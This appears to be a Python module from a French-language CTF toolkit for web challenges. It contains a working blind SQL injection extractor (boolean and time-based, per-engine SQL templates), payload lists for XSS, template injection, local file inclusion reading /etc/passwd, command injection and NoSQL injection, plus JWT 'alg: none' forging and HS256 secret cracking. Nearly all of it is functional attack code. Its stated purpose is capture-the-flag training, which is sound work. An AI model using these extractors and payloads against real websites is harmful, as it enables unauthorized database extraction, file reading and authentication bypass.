"""Boîte à outils web plus poussée : injection SQL aveugle (boolean-based et
time-based) avec extraction automatique par recherche dichotomique, et
testeurs rapides XSS / SSTI / LFI / commande / NoSQLi / JWT.

Tout ceci cible le service **fourni par le challenge** (host/port/URL de
l'énoncé) — ce sont des outils pédagogiques de CTF, pas des scanners de
masse : il n'y a ni crawling automatique ni liste de cibles.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import string
import time
from dataclasses import dataclass, field
from typing import Literal

import httpx

PRINTABLE = string.printable[:95]  # espace -> ~ (codes 32..126)

# ── Gabarits SQL par moteur ──────────────────────────────────────────────
SQL_ENGINES = {
    "mysql": {
        "length": "LENGTH({q})",
        "char_at": "ASCII(SUBSTRING({q},{i},1))",
        "sleep_if": "IF({cond},SLEEP({delay}),0)",
    },
    "postgres": {
        "length": "LENGTH({q})",
        "char_at": "ASCII(SUBSTRING({q},{i},1))",
        "sleep_if": "(CASE WHEN {cond} THEN pg_sleep({delay}) ELSE pg_sleep(0) END)",
    },
    "mssql": {
        "length": "LEN({q})",
        "char_at": "ASCII(SUBSTRING({q},{i},1))",
        "sleep_if": "IF {cond} WAITFOR DELAY '0:0:{delay}'",  # usage particulier (statement, pas expression)
    },
    "sqlite": {
        "length": "LENGTH({q})",
        "char_at": "UNICODE(SUBSTR({q},{i},1))",
        "sleep_if": None,  # pas de sleep natif -> non supporté en time-based
    },
}

# Payload "wrapper" classiques pour sortir d'une chaîne/entier et injecter une
# condition booléenne — l'utilisateur choisit celui qui correspond au contexte
# (après test manuel ou via /sqli/calibrate).
#
# Piège vérifié en conditions réelles (dry-run sur un faux formulaire de
# login) : les wrappers "AND" supposent que la condition de base (ex:
# id=1, password='x') est déjà VRAIE sans l'injection -- vrai pour un
# id d'URL, FAUX pour un champ de login (password='x' est faux puisque ce
# n'est jamais le vrai mot de passe). Sur un login, `AND (cond)` reste
# bloqué à faux quelle que soit `cond` : il faut OR pour que `cond` seule
# décide, et c'est justement le cas le plus courant en CTF web.
BOOLEAN_WRAPPERS = {
    "int": "{base} AND ({cond})",
    "int_or": "{base} OR ({cond})",
    "string_single": "{base}' AND ({cond}) AND '1'='1",
    "string_double": '{base}" AND ({cond}) AND "1"="1',
    "string_single_comment": "{base}' AND ({cond})-- -",
    "string_double_comment": '{base}" AND ({cond})-- -',
    "string_single_or_comment": "{base}' OR ({cond})-- -",
    "string_double_or_comment": '{base}" OR ({cond})-- -',
}


@dataclass
class Oracle:
    mode: Literal["marker_present", "marker_absent", "length_diff", "status_diff", "time"]
    true_marker: str | None = None
    true_len: int | None = None
    false_len: int | None = None
    tolerance: int = 0
    true_status: int | None = None
    time_threshold: float = 3.0


def make_client(via_caido: bool = False, timeout: float = 15) -> httpx.AsyncClient:
    """Client httpx nu, ou routé à travers le proxy Caido si demandé (c'est
    ainsi que toute requête faite par le toolkit atterrit dans l'historique
    de Caido, exactement comme un navigateur configuré avec son proxy)."""
    if not via_caido:
        return httpx.AsyncClient(follow_redirects=True, timeout=timeout)
    from . import caido_integration
    proxy = caido_integration.get_caido_proxy_url()
    ca_cert = caido_integration.get_caido_ca_cert_path()
    return httpx.AsyncClient(follow_redirects=True, timeout=timeout, proxy=proxy,
                              verify=ca_cert or False)


async def send_request(client: httpx.AsyncClient, url: str, method: str = "GET",
                        data: str | None = None, headers: dict | None = None,
                        cookie: str | None = None, timeout: float = 15) -> tuple[httpx.Response | None, float, str | None]:
    hdrs = dict(headers or {})
    if cookie:
        hdrs["Cookie"] = cookie
    start = time.monotonic()
    try:
        if method.upper() == "POST":
            # sans Content-Type explicite, la plupart des backends (PHP en tête)
            # ne remplissent jamais $_POST et le corps est silencieusement
            # ignoré -- vérifié en pratique (root-me web-serveur/ch54 : la
            # même requête ne déclenche rien sans ce header, et fonctionne
            # avec). Ne pas écraser un Content-Type déjà fourni par l'appelant
            # (ex: JSON brut pour une API).
            if data is not None and not any(k.lower() == "content-type" for k in hdrs):
                hdrs["Content-Type"] = "application/x-www-form-urlencoded"
            resp = await client.post(url, content=data, headers=hdrs, timeout=timeout)
        else:
            resp = await client.get(url, headers=hdrs, timeout=timeout)
        elapsed = time.monotonic() - start
        return resp, elapsed, None
    except Exception as e:  # noqa: BLE001
        elapsed = time.monotonic() - start
        return None, elapsed, str(e)


def evaluate_oracle(resp: httpx.Response | None, elapsed: float, oracle: Oracle) -> bool:
    if oracle.mode == "time":
        return elapsed >= oracle.time_threshold
    if resp is None:
        return False
    if oracle.mode == "marker_present":
        return (oracle.true_marker or "") in resp.text
    if oracle.mode == "marker_absent":
        return (oracle.true_marker or "") not in resp.text
    if oracle.mode == "status_diff":
        return resp.status_code == (oracle.true_status or 200)
    if oracle.mode == "length_diff":
        n = len(resp.text)
        if oracle.true_len is None or oracle.false_len is None:
            return False
        return abs(n - oracle.true_len) <= abs(n - oracle.false_len)
    return False


def build_payload(wrapper: str, base: str, cond: str) -> str:
    tmpl = BOOLEAN_WRAPPERS.get(wrapper, BOOLEAN_WRAPPERS["int"])
    return tmpl.format(base=base, cond=cond)


@dataclass
class ExtractProgress:
    extracted: str = ""
    length: int | None = None
    requests_sent: int = 0
    done: bool = False
    truncated_by_budget: bool = False
    error: str | None = None


async def blind_extract(
    *, url_template: str, method: str, data_template: str | None,
    headers: dict | None, cookie: str,
    oracle: Oracle, engine: str, wrapper: str, base_value: str,
    query: str, max_length: int, time_based_delay: float, time_based: bool,
    request_timeout: float, time_budget_seconds: float, via_caido: bool = False,
) -> ExtractProgress:
    """Extraction par dichotomie : d'abord la longueur de `query`, puis
    chaque caractère par recherche binaire sur le code ASCII (log2(95) ~ 7
    requêtes par caractère -- bien plus rapide qu'un parcours linéaire)."""
    eng = SQL_ENGINES.get(engine)
    if eng is None:
        return ExtractProgress(error=f"moteur inconnu: {engine}")
    if time_based and eng["sleep_if"] is None:
        return ExtractProgress(error=f"{engine} ne supporte pas l'extraction par délai ici")

    progress = ExtractProgress()
    deadline = time.monotonic() + time_budget_seconds

    async def ask(cond: str) -> bool:
        if time.monotonic() > deadline:
            raise TimeoutError("budget de temps dépassé")
        if time_based:
            # IF/CASE renvoie 0 dans tous les cas (après avoir dormi si la
            # condition est vraie) -> on compare juste à 0 pour rester une
            # expression booléenne valide dans le wrapper (seul le délai
            # mesuré compte, pas le résultat de la page).
            sleep_expr = eng["sleep_if"].format(cond=cond, delay=time_based_delay)
            payload = build_payload(wrapper, base_value, f"0=({sleep_expr})" if engine != "mssql" else sleep_expr)
        else:
            payload = build_payload(wrapper, base_value, cond)
        url = url_template.replace("{PAYLOAD}", payload)
        data = data_template.replace("{PAYLOAD}", payload) if data_template else None
        async with make_client(via_caido, timeout=request_timeout) as client:
            resp, elapsed, err = await send_request(client, url, method, data, headers, cookie, request_timeout)
        progress.requests_sent += 1
        if err and oracle.mode != "time":
            return False
        return evaluate_oracle(resp, elapsed, oracle)

    try:
        # 0. auto-test : une condition toujours vraie doit remonter vraie et
        # une toujours fausse doit remonter fausse avec CE wrapper précis,
        # sinon toute la dichotomie qui suit renvoie silencieusement 0/vide
        # sans jamais le dire (bug vérifié en conditions réelles : wrapper
        # "AND" utilisé sur un champ dont la valeur de base n'est jamais
        # vraie, ex: password='x' sur un login -- la condition injectée
        # n'a alors plus aucune influence sur le résultat).
        sanity_true = await ask("1=1")
        sanity_false = await ask("1=2")
        if not sanity_true or sanity_false:
            return ExtractProgress(
                requests_sent=progress.requests_sent,
                error=("Le wrapper ne semble pas fonctionner sur ce point d'injection : "
                       "une condition toujours vraie (1=1) ne remonte pas vraie, ou une "
                       "toujours fausse (1=2) ne remonte pas fausse. Vérifie le calibrage, "
                       "ou essaie un wrapper OR (string_single_or_comment) si la valeur de "
                       "base de ce champ n'est jamais vraie par elle-même (ex: un champ de "
                       "mot de passe)."),
            )

        # 1. longueur par dichotomie (bornes 0..max_length)
        lo, hi = 0, max_length
        length_cond_fn = lambda n: f"{eng['length'].format(q=query)}>{n}"  # noqa: E731
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if await ask(length_cond_fn(mid - 1)):
                lo = mid
            else:
                hi = mid - 1
        progress.length = lo

        # 2. chaque caractère par dichotomie sur le code ASCII [32,126]
        out = []
        for i in range(1, lo + 1):
            clo, chi = 32, 126
            while clo < chi:
                cmid = (clo + chi + 1) // 2
                cond = f"{eng['char_at'].format(q=query, i=i)}>={cmid}"
                if await ask(cond):
                    clo = cmid
                else:
                    chi = cmid - 1
            out.append(chr(clo))
            progress.extracted = "".join(out)
        progress.done = True
    except TimeoutError:
        progress.truncated_by_budget = True
    except Exception as e:  # noqa: BLE001
        progress.error = str(e)
    return progress


# ── Payloads XSS / SSTI / LFI / commande / NoSQLi (listes classiques) ──
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "'><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    "\"autofocus onfocus=alert(1) x=\"",
]

SSTI_POLYGLOTS = {
    "jinja2/twig": "{{7*7}}",
    "freemarker": "${7*7}",
    "velocity": "#set($x=7*7)$x",
    "erb_ruby": "<%= 7*7 %>",
    "smarty": "{7*7}",
    "pug": "#{7*7}",
}
SSTI_EXPECTED = "49"

LFI_PAYLOADS = [
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..\\..\\..\\..\\windows\\win.ini",
]
LFI_MARKERS = ["root:x:0:0", "[extensions]", "<?php"]

CMDI_PAYLOADS_TIME = [
    "; sleep {d}",
    "| sleep {d}",
    "`sleep {d}`",
    "$(sleep {d})",
    "; ping -c {d} 127.0.0.1",
]

NOSQLI_PAYLOADS = [
    {"$ne": None},
    {"$ne": ""},
    {"$gt": ""},
    {"$regex": "^a"},
    "' || '1'=='1",
    "admin' || '1'=='1",
]


FLAG_RE = re.compile(r"[A-Za-z0-9_]{2,15}\{[^{}\r\n]{2,160}\}")
# Beaucoup de challenges root-me "web-serveur" ne donnent pas un flag au
# format classique category{...} mais une phrase en clair ("the validation
# password is: X", "le mot de passe est X") à recopier sur le site -- un
# testeur qui ne cherche QUE le format category{...} dit "pas de flag" à tort
# alors que la réponse est juste là dans la page (vérifié en pratique :
# root-me web-serveur ch68 répondait "pas de flag" malgré "the validation
# password is: Ip_$po0Fing" visible dans body_preview).
_HINT_RE = re.compile(
    r"(mot de passe|password|r[ée]ponse|answer|secret|flag|code de validation)"
    r"\s*(?:de validation)?\s*(?:is|:|est)?\s*[:\-]?\s*([^\s][^\n]{2,80})",
    re.I,
)


def find_flag_hints(text: str) -> dict:
    """Flags au format classique + phrases "le mot de passe est X" etc,
    tags HTML neutralisés avant la recherche de ces dernières pour ne pas
    rater une valeur coupée par un <strong> ou un retour à la ligne."""
    flags = FLAG_RE.findall(text)
    # les marqueurs de commentaire (<!-- -->) sont retirés À PART, en gardant
    # le contenu : un commentaire n'a souvent aucun ">" dedans, donc le
    # strip-tags générique juste après avalerait tout le commentaire (et le
    # mot de passe avec) comme si c'était une seule balise géante -- bug
    # vérifié en pratique (root-me web-serveur ch1 : mot de passe perdu).
    clean = re.sub(r"<!--|-->", " ", text)
    clean = re.sub(r"<[^>]+>", " ", clean)
    clean = re.sub(r"[ \t]+", " ", clean)
    hints = [m.group(0).strip() for m in _HINT_RE.finditer(clean)]
    return {"flags": flags, "hints": hints[:5]}


def jwt_decode(token: str) -> dict:
    parts = token.split(".")
    if len(parts) < 2:
        raise ValueError("JWT invalide (attendu header.payload.signature)")

    def b64(s: str) -> bytes:
        pad = "=" * (-len(s) % 4)
        return base64.urlsafe_b64decode(s + pad)

    header = json.loads(b64(parts[0]))
    payload = json.loads(b64(parts[1]))
    signature = parts[2] if len(parts) > 2 else ""
    return {"header": header, "payload": payload, "signature": signature}


def jwt_forge_alg_none(payload: dict) -> str:
    def b64(obj: dict) -> str:
        raw = json.dumps(obj, separators=(",", ":")).encode()
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()
    header = {"alg": "none", "typ": "JWT"}
    return f"{b64(header)}.{b64(payload)}."


def jwt_crack_hs256(token: str, wordlist_path: str, max_candidates: int = 200_000) -> dict:
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("JWT invalide")
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    target_sig = parts[2]

    def b64url(raw: bytes) -> str:
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

    tried = 0
    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            secret = line.rstrip("\n")
            if not secret:
                continue
            tried += 1
            if tried > max_candidates:
                return {"found": False, "tried": tried}
            sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
            if b64url(sig) == target_sig:
                return {"found": True, "secret": secret, "tried": tried}
    return {"found": False, "tried": tried}
